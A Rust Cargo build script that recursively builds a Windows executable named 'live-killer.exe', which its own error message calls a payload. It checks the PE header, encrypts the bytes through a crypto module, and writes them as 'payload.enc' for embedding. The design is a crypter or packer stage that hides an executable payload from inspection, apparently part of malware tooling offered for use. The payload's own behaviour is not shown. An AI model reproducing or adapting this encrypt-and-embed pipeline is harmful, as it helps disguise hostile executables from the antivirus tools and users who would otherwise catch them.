#[cfg(not(feature = "plain"))]
#[path = "src/crypto.rs"]
mod crypto;

#[cfg(feature = "plain")]
fn main() {
    return;
}

#[cfg(not(feature = "plain"))]
fn main() {
    use std::env;
    use std::fs;
    use std::path::PathBuf;
    use std::process::Command;
    let manifest =
        PathBuf::from(env::var("CARGO_MANIFEST_DIR").unwrap_or_else(|_| String::from(".")));
    let target = env::var("TARGET").unwrap_or_else(|_| String::from("x86_64-pc-windows-gnu"));
    let profile = env::var("PROFILE").unwrap_or_else(|_| String::from("release"));
    let profile_dir = if profile == "release" {
        String::from("release")
    } else {
        String::from("debug")
    };
    let nested_target = manifest.join("target").join("plain-bundle");
    let cargo = env::var_os("CARGO").unwrap_or_else(|| "cargo".into());
    let mut command = Command::new(cargo);
    command.current_dir(&manifest);
    command.arg("build");
    if profile == "release" {
        command.arg("--release");
    }
    command
        .args(["--features", "plain", "--target", &target, "--target-dir"])
        .arg(&nested_target);
    let status = command
        .status()
        .unwrap_or_else(|err| panic!("cannot run nested cargo build: {err}"));
    if !status.success() {
        panic!("plain live-killer payload build failed with {status}");
    }
    let payload = nested_target
        .join(&target)
        .join(&profile_dir)
        .join("live-killer.exe");
    let mut bytes = fs::read(&payload)
        .unwrap_or_else(|err| panic!("cannot read {}: {err}", payload.display()));
    if bytes.len() < 2 || bytes[0] != b'M' || bytes[1] != b'Z' {
        panic!("payload is not a PE executable: {}", payload.display());
    }
    crypto::apply(&mut bytes);
    let out_dir = PathBuf::from(env::var("OUT_DIR").unwrap_or_else(|_| String::from("out")));
    let out = out_dir.join("payload.enc");
    fs::write(&out, &bytes)
        .unwrap_or_else(|err| panic!("cannot write {}: {err}", out.display()));
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=src");
    return;
}
